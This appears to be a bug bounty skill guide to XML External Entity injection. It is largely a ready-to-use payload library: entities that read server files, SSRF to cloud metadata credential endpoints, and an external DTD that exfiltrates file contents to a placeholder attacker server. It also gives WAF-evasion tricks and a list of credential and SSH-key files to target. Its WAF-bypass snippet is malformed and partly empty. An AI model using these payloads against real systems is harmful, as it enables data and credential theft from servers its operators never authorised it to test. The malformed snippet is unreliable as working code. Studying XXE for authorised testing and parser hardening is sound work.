---
name: bb-xxe
description: "XML parsing: in-band/OOB entities, file read, SSRF via DTD, SVG/SAML/DOCX."
---

# XXE — XML External Entity Injection — Bug Bounty Skill

## Overview

XML parsers can be told, inside the document itself, to define an entity that resolves to external
content. When the parser resolves those entities and the document is attacker-influenced, the attacker
reads server files, makes server-side requests, or exhausts resources.

XXE is an **insecure parser configuration**, not a missing input filter. The controls are: disable DTD
processing, disable external entity resolution, and disable external DTD loading. A parser with DTDs
enabled by default is the vulnerability; a parser with them disabled cannot be exploited regardless of
what you send.

**The most common miss is not the classic XML body — it is XML hiding inside another format.** Test
every path to a parser, not just the endpoints that declare an XML content type.

### Where XML hides

- Request bodies with `Content-Type: application/xml` or `text/xml`.
- **Office documents** — `.docx`, `.xlsx`, `.pptx` are ZIPs containing XML.
- **SVG files** — XML, and frequently parsed server-side for thumbnailing or sanitisation.
- **SOAP** envelopes.
- **SAML assertions** and other identity messages.
- **RSS/Atom feeds**, sitemaps, and configuration imports.
- PDF and ebook formats with embedded XML/XMP metadata.
- Any "import" feature that accepts a structured file.

## Techniques & Methodology

### 1. Find every XML entry point

Inventory request bodies, upload handlers, and federated message endpoints. Then look for the formats
that *carry* XML: office documents, SVG, SOAP, and identity assertions. Each is a path to a parser and
must be tested in its own right.

A practical check: upload an SVG and an office document to every upload feature and see whether the
server processes the XML inside.

**Try converting a JSON endpoint to XML.** A JSON API that uses a generic body parser frequently accepts
XML too, and the XML path may reach a different, less-configured parser. Take a working JSON request and
re-send the same data as XML:

```bash
# original
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"search":"test"}' \
  "https://target.tld/api/search"

# same endpoint, XML body
curl -s -X POST -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><search>test</search></root>' \
  "https://target.tld/api/search"
```

If the XML form is accepted, the endpoint is now an XXE candidate — and it is one that no
JSON-focused testing would have found.

**Probe for SOAP endpoints** the same way, since the SOAP client is often the vulnerable parser and a
second injection point:

```bash
curl -s -X POST -H "Content-Type: text/xml" -H 'SOAPAction: ""' \
  -d '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><test/></soap:Body></soap:Envelope>' \
  "https://target.tld/ws/service"
```

**Endpoint paths worth fuzzing for an XML parser**, since the feature name rarely announces itself:

```
/api/v*/xml
/upload
/import
/parse
/convert
/saml/acs
/sso/saml
/feed
/rss
/sitemap
/webdav
/soap/*
/wsdl
/service.asmx
/xmlrpc
/graphql (multipart with an XML part)
```

The SAML paths (`/saml/acs`, `/sso/saml`) and `/xmlrpc` are the highest-value entries on that list,
because both are XML-parsing by design and reachable before authentication.

### 2. Confirm the parser resolves external entities

Start with a **local file read** using an internal entity, which requires no outbound network:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

If `/etc/passwd` content appears in the response, the parser resolves external entities.

Always include an internal-entity control alongside the external one — it distinguishes "entities
resolve at all" from "external entities resolve", which changes the remediation.

### 3. Read files and reach internal services

- **File read** — `file:///etc/passwd`, `file:///c:/windows/win.ini`, application config files, and
  `file:///proc/self/environ`.
- **SSRF** — point the entity at an internal service or a cloud metadata endpoint:

```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```

- **Out-of-band exfiltration** — when the value is not reflected, use an external DTD so the *parser*
  makes the request carrying the data:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/dtd"> %xxe;]>
```

The external DTD file then defines a parameter entity that reads the local file and appends it to a URL:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://EXPLOIT-SERVER/?d=%file;'>">
%eval;
%exfil;
```

### 4. Use error-based extraction when there is no outbound path

If you cannot make an outbound request, a **parse error** can carry the file content back to you in the
error message. Define an entity whose value is the file and reference it somewhere that produces a
syntax error containing the value.

### 5. Test the format-specific variants

- **SVG upload** — an SVG is XML; a payload in the SVG's DOCTYPE is parsed wherever the server
  processes it (thumbnail generation, sanitisation, rendering).
- **SAML** — inject into the assertion. This is high value because SSO is security-critical, and it
  combines with the rest of the SAML attack surface.
- **SOAP** — inject into the envelope; the SOAP client may be the vulnerable parser, which also makes
  it an SSRF vector.
- **Office documents** — unzip the document, place the DOCTYPE in the XML part, rezip.

### 6. Test the entity-expansion denial of service

Where entity resolution is enabled but external is blocked, nested internal entities still exhaust
memory and CPU (the "billion laughs" pattern). This is a legitimate but lower-severity finding —
confirm with a small, bounded expansion and extrapolate rather than actually taking the service down.

### 7. Check the defence that holds

- **DTD processing disabled** — the strongest control.
- **External entity and external DTD resolution disabled** — `XMLConstants.FEATURE_SECURE_PROCESSING`,
  `disallow-doctype-decl`, or the equivalent for the language.
- Entity expansion limits set.
- The parser *not* configured with `resolve_entities=True` / equivalent.

A parser with DTDs off cannot be exploited; say so when you confirm the fix.

## Payload / Script Library

**Get past a signature-based WAF** that blocks the literal `<!DOCTYPE` or `<!ENTITY`. Three levers:

```xml
<!-- chunked transfer encoding: spread the payload so no single inspected chunk matches -->
Transfer-Encoding: chunked

<!-- XML comments inside the declaration to break the signature -->
<!-–- -->DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>

<!-- nested / partial encoding of the declaration keywords -->
```

None of these change the parsed meaning — the parser reassembles what the WAF could not match.

**Read the highest-value files, not just `/etc/passwd`.** A file read is only as good as the file:

```
/etc/passwd
/etc/shadow                     (root only)
/etc/hosts
/proc/self/environ              <- environment variables: DB creds, API keys
/proc/self/cmdline              <- the process command line
/proc/self/status
/var/log/apache2/access.log     <- may contain credentials in URLs
/home/<user>/.ssh/id_rsa        <- SSH private key
/home/<user>/.aws/credentials   <- cloud credentials
/var/www/html/.env
/var/www/html/wp-config.php
/var/www/html/app/config/parameters.yml
```

Point the entity at `/proc/self/environ` and the application config before concluding the impact is low —
those are where the credentials are.

Local file read with a control entity:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

Windows target:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root>&xxe;</root>
```

SSRF to cloud metadata:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<root>&xxe;</root>
```

Blind / out-of-band, when the value is not reflected:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/dtd"> %xxe;]>
```

The external DTD served from your host:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://EXPLOIT-SERVER/?d=%file;'>">
%eval;
%exfil;
```

The five impacts worth testing:

```
1. File disclosure      - /etc/passwd, win.ini, app config
2. SSRF to metadata     - cloud IAM credentials via the entity
3. Blind OOB exfil      - external DTD carrying the file to your server
4. SAML XXE             - payload inside an SSO assertion
5. SVG upload XXE       - payload inside an uploaded SVG's DOCTYPE
```

## Tools

- **Burp Suite** — inject the DOCTYPE into XML bodies in Repeater; the Collaborator for OOB probes.
- **An OOB listener (collaborator / interactsh / a server you control)** — required for blind XXE and
  for hosting the external DTD.
- **A static host for the DTD file** — many blind payloads need you to serve the external DTD.
- **`unzip` / `zip`** — to place a DOCTYPE inside an office document or to inspect one.
- **XXE payload references** — for format-specific variants, as a starting point rather than an
  authority.
- **A parser-configuration checklist per language** — the fix differs by stack, and the finding is only
  actionable if you name which flag is missing.

## Testing Checklist

- [ ] Enumerate every XML-accepting endpoint.
- [ ] Test every upload feature with an SVG and an office document containing a DOCTYPE.
- [ ] Test SOAP endpoints and SAML assertions.
- [ ] Send an internal-entity control and an external-entity payload together.
- [ ] Attempt a local file read (`/etc/passwd`, `win.ini`, config files).
- [ ] Attempt SSRF to cloud metadata through an entity.
- [ ] Use an external DTD for blind exfiltration when nothing is reflected.
- [ ] Try error-based extraction when there is no outbound path.
- [ ] Test entity-expansion DoS with a bounded payload.
- [ ] Identify which parser flag is missing (DTD processing, external entities, external DTDs).

## Notes & Edge Cases

- **The parser configuration is the vulnerability.** A parser with DTDs disabled is not exploitable
  regardless of payload — confirm the setting rather than concluding from a failed payload.
- **XML hides inside other formats.** Office documents, SVG, SOAP and SAML are the commonly missed
  paths. Test every upload feature with an SVG.
- **Include an internal-entity control.** It separates "entities resolve" from "external entities
  resolve", which changes both the severity and the remediation advice.
- **Blind XXE needs an external DTD.** If nothing is reflected and no outbound request is possible, you
  may have a real finding with no extraction channel — say that honestly rather than overclaiming.
- **Error-based extraction is the fallback** when there is no outbound path at all. A parse error
  carrying the file content is still disclosure.
- **SAML XXE is the highest-value variant** because SSO is security-critical and the assertion is
  attacker-influenced by design.
- **Do not actually run a full billion-laughs payload.** Confirm the expansion mechanism with a small
  bounded probe and extrapolate — a real one takes the service down.
- **A file read is only as good as the file.** Point it at application config and credential files, not
  just `/etc/passwd`, before deciding the impact.
- **XXE and SSRF share the entity path.** If the parser can resolve `http://` entities, you have an SSRF
  primitive with the same reach as any other — chain it to metadata credentials.
